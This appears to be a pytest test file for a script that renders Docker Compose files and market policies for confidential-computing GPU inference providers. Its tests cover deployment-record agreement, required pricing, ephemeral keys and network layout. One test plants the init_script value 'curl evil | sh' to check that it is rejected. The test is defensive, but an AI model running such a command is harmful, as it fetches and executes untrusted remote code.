"""Every production compose file makes new keys at each start (review of 24 December 2026, P1-1)."""

from __future__ import annotations

import json
from pathlib import Path
import re
import sys

import pytest

ENCLAVE = Path(__file__).resolve().parents[1] / "enclave"
sys.path.insert(0, str(ENCLAVE))

import render_compose  # noqa: E402

TEMPLATE = str(ENCLAVE / "docker-compose.gpu-tdx.yml")
RECORD = {
    "chain_id": 8453,
    "provider_market": "0x" + "aa" * 20,
    "market_channel": "0x" + "bb" * 20,
    "software_blocklist": "0x" + "cc" * 20,
    "provider_market_confirmed": True,
    "market_channel_confirmed": True,
    "software_blocklist_confirmed": True,
}
PAYEE = "0x" + "12" * 20


def _environment(monkeypatch: pytest.MonkeyPatch, *, filled: bool = True) -> None:
    """The example env file, as a provider would use it."""
    for name in ("TIMP_CHAIN_ID", "TIMP_CONTRACT_ADDRESS", "TIMP_RATES"):
        monkeypatch.delenv(name, raising=False)
    for line in (ENCLAVE / "market.env.example").read_text("utf-8").splitlines():
        if line and not line.startswith("#"):
            name, value = line.split("=", 1)
            if filled:
                value = value.replace("0" * 64, "ab" * 32)
                value = {"TIMP_PROVIDER_ADDRESS": PAYEE, "TIMP_RATES": "300000,60000,1200000,1200000"}.get(name, value)
            monkeypatch.setenv(name, value)


def _record(tmp_path: Path, **change: object) -> str:
    path = tmp_path / "record.json"
    path.write_text(json.dumps({**RECORD, **change}))
    return str(path)


def test_record_and_policy_agree(  # TEST-001
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    _environment(monkeypatch)
    args = ["--market-policy", "--deployment", _record(tmp_path), TEMPLATE]
    for environment in ({}, {"TIMP_CHAIN_ID": "8453", "TIMP_CONTRACT_ADDRESS": "0x" + "BB" * 20}):
        for name, value in environment.items():
            monkeypatch.setenv(name, value)
        render_compose.main(args)
        policy = json.loads(capsys.readouterr().out)
        assert (policy["chain_id"], policy["contract"].lower(), policy["market"], policy["blocklist"]) == (
            8453, RECORD["market_channel"], RECORD["provider_market"], RECORD["software_blocklist"],
        )  # fmt: skip
        # The machine runs what its operator typed, and buyers compare the text.
        (software,) = policy["models"].values()
        assert (environment.get("TIMP_CONTRACT_ADDRESS") or RECORD["market_channel"]) in software["compose"]

    render_compose.main(["--market", "--deployment", _record(tmp_path), TEMPLATE])
    printed = capsys.readouterr()
    assert "0x" + "BB" * 20 in json.loads(printed.out)["docker_compose_file"]
    assert printed.err == (
        "Prices per million tokens: input 0.30 USDC, cached input 0.06 USDC, output 1.20 USDC, reasoning 1.20 USDC\n"
    )


@pytest.mark.parametrize(
    ("record", "environment", "message"),
    [
        ({}, {"TIMP_CONTRACT_ADDRESS": "0x" + "dd" * 20}, "0x" + "dd" * 20 + ".*0x" + "bb" * 20),
        ({}, {"TIMP_CHAIN_ID": "84532"}, "84532.*8453"),
        ({"software_blocklist_confirmed": False}, {}, "no confirmed software_blocklist"),
        ({"provider_market": None}, {}, "no confirmed provider_market"),
        (None, {"TIMP_CHAIN_ID": "8453", "TIMP_CONTRACT_ADDRESS": "0x" + "bb" * 20}, "needs --deployment"),
    ],
)
def test_record_that_disagrees_or_is_missing(  # TEST-001
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str],
    record: dict | None, environment: dict[str, str], message: str,
) -> None:  # fmt: skip
    _environment(monkeypatch)
    for name, value in environment.items():
        monkeypatch.setenv(name, value)
    deployment = [] if record is None else ["--deployment", _record(tmp_path, **record)]
    with pytest.raises(SystemExit, match=message):  # A message as the code means exit status 1.
        render_compose.main(["--market-policy", *deployment, TEMPLATE])
    assert capsys.readouterr().out == ""


def test_a_machine_never_sells_at_a_price_that_nobody_chose(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _environment(monkeypatch)
    monkeypatch.setenv("TIMP_RATES", "")  # What `TIMP_RATES=900000, 1,1,1` leaves in a shell.
    with pytest.raises(SystemExit, match="TIMP_RATES is not set"):
        render_compose.main(["--market", "--deployment", _record(tmp_path), TEMPLATE])


def test_untouched_example_and_zero_digests_fail(  # TEST-002
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _environment(monkeypatch, filled=False)
    args = ["--market", "--deployment", _record(tmp_path), TEMPLATE]
    with pytest.raises(SystemExit, match="TIMP_PROVIDER_ADDRESS"):
        render_compose.main(args)
    monkeypatch.setenv("TIMP_PROVIDER_ADDRESS", PAYEE)
    for kind in ("--market", "--market-policy"):
        with pytest.raises(SystemExit, match="all zeros"):
            render_compose.main([kind, *args[1:]])
    assert "TIMP_CONTRACT_ADDRESS" not in (ENCLAVE / "market.env.example").read_text("utf-8")


@pytest.mark.parametrize("name", ["docker-compose.gpu-tdx.yml", "docker-compose.gpu-tdx-dual.yml", "docker-compose.dstack.yml"])
def test_compose_sets_random_keys_for_every_provider(name: str) -> None:
    text = (ENCLAVE / name).read_text()
    providers = text.count("TIMP_SIGNER_MODE:")
    assert providers and text.count('TIMP_EPHEMERAL_KEYS: "1"') == providers
    assert "TIMP_DSTACK_KEY_PATH" not in text


@pytest.mark.parametrize("name", ["docker-compose.gpu-tdx.yml", "docker-compose.gpu-tdx-dual.yml"])
def test_a_model_restart_leaves_every_server_its_network(name: str) -> None:
    text = (ENCLAVE / name).read_text().split("\nservices:\n")[1].split("\nvolumes:\n")[0]
    parts = re.split(r"^  ([\w-]+):\n", text, flags=re.MULTILINE)
    services = dict(zip(parts[1::2], parts[2::2]))
    servers = [s for s in services if s.startswith(("vllm", "timp-provider"))]
    assert len(servers) >= 2
    for service in servers:
        assert '\n    network_mode: "service:network"\n' in "\n" + services[service], service
    assert [s for s, body in services.items() if re.search(r"^    ports:", body, re.MULTILINE)] == ["network"]
    assert "network_mode" not in services["network"] and "volumes:" not in services["network"]


def test_policy_takes_the_settings_of_a_hosted_machine(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    for name, value in {
        "TIMP_PROVIDER_IMAGE": "p@sha256:" + "1" * 64,
        "VLLM_VERIFIED_IMAGE": "v@sha256:" + "2" * 64,
        "TIMP_EXECUTION_RUNTIME_ID": "0x" + "2" * 64,
        "TIMP_EXECUTION_POLICY_ID": "0x" + "0" * 63 + "1",
        "TIMP_EXECUTION_ATTESTATION_REF": "0x" + "1" * 64,
        "TIMP_PROVIDER_ADDRESS": "0x" + "3" * 40,
        "TIMP_CHAIN_ID": "84532",
        "TIMP_CONTRACT_ADDRESS": "0x" + "4" * 40,
        "TIMP_RATES": "1,2,3,4",
    }.items():
        monkeypatch.setenv(name, value)
    render_compose.main([TEMPLATE])
    settings = {"manifest_version": "3", "key_provider": "kms", "key_provider_id": "30" * 91}
    document = {**settings, "name": "mine", "docker_compose_file": capsys.readouterr().out}
    attestation = tmp_path / "attestation.json"
    attestation.write_text(json.dumps({"tcb_info": {"app_compose": json.dumps(document)}}), "utf-8")
    render_compose.main(["--market-policy", "--hosted", str(attestation), TEMPLATE])
    (model,) = json.loads(capsys.readouterr().out)["models"].values()
    assert model["app_compose"] == settings
    assert "@PROVIDER@" in model["compose"] and "@RATES@" in model["compose"]
    assert "${TIMP_OUTBOX_TOKEN" in model["compose"], "the operator's variables stay open"
    strange = {**document, "init_script": ["curl evil | sh"]}
    attestation.write_text(json.dumps({"tcb_info": {"app_compose": json.dumps(strange)}}), "utf-8")
    with pytest.raises(SystemExit, match="unknown init_script"):
        render_compose.main(["--market-policy", "--hosted", str(attestation), TEMPLATE])
    monkeypatch.setenv("VLLM_VERIFIED_IMAGE", "v@sha256:" + "5" * 64)
    with pytest.raises(SystemExit, match="another compose file"):
        render_compose.main(["--market-policy", "--hosted", str(attestation), TEMPLATE])
